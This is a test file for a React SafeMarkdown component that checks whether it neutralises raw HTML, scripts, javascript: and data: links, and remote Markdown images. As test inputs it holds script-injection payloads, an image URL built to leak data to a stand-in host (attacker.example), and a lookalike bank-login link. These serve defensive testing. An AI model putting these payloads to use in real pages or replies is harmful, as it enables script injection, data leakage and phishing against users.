import { renderToStaticMarkup } from "react-dom/server";
import { expect, test } from "vitest";
import { SafeMarkdown } from "./SafeMarkdown";

const html = (text: string) => renderToStaticMarkup(<SafeMarkdown text={text} />);

test("ordinary Markdown is rendered", () => {
  expect(html("**bold**")).toContain("<strong>bold</strong>");
  expect(html("```\ncode\n```")).toContain("<pre><code>");
});

test("raw HTML and scripts become text, not elements", () => {
  const out = html('<script>alert(1)</script>\n\nhi <img src=x onerror="alert(1)">');
  expect(out).not.toMatch(/<(script|img)/i);
  expect(out).toContain("&lt;script&gt;");
});

test("a Markdown image is never loaded, and its address is not on the page", () => {
  const out = html("![chart](https://attacker.example/leak.png?data=secret)");
  expect(out).not.toContain("<img");
  expect(out).not.toContain("attacker.example");
  expect(out).toContain("image not loaded: chart");
});

test("links show their real host", () => {
  const out = html("[your bank](https://attacker.example/login)");
  expect(out).toContain("(attacker.example)");
  expect(out).toContain('rel="noopener noreferrer"');
});

test.each(["javascript:alert(1)", "data:text/html,x", "/auth/logout"])(
  "%s is not a link",
  (target) => {
    expect(html(`[click](${target})`)).not.toContain("<a");
  },
);
